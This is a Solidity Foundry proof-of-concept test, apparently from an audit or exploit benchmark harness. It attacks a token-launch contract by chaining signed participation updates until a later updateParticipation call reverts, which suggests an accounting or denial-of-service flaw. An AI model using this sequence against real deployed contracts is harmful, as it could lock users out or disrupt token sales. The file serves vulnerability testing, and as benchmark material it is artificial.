// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_175_L10_r4 is ExhibitHarness {
    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 2e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(testLaunchGroupId, address(currency), cfg, settings);
    }

    function _makePartReq(bytes32 partId, uint256 tokenAmount)
        private
        view
        returns (ParticipationRequest memory)
    {
        return ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: partId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function _makeUpdateReq(bytes32 prevId, bytes32 newId, uint256 tokenAmount)
        private
        view
        returns (UpdateParticipationRequest memory)
    {
        return UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: testUserId,
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        _createGroup();

        bytes32 p1 = keccak256("p1");
        ParticipationRequest memory req = _makePartReq(p1, 1000e18);
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(user1);
        currency.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();

        bytes32 p2 = keccak256("p2");
        UpdateParticipationRequest memory u1 = _makeUpdateReq(p1, p2, 900e18);
        bytes memory sig1 = _signRequest(abi.encode(u1));
        vm.prank(user1);
        bool okBefore = _probe("update", address(launch), abi.encodeCall(launch.updateParticipation, (u1, sig1)));
        assertTrue(okBefore, "probe1 failed");

        bytes32 p3 = keccak256("p3");
        UpdateParticipationRequest memory u2 = _makeUpdateReq(p2, p3, 800e18);
        bytes memory sig2 = _signRequest(abi.encode(u2));
        vm.prank(user1);
        launch.updateParticipation(u2, sig2);

        bytes32 p4 = keccak256("p4");
        UpdateParticipationRequest memory u3 = _makeUpdateReq(p3, p4, 700e18);
        bytes memory sig3 = _signRequest(abi.encode(u3));
        vm.prank(user1);
        bool okAfter = _probe("update", address(launch), abi.encodeCall(launch.updateParticipation, (u3, sig3)));
        assertFalse(okAfter, "probe2 should revert");
    }
}
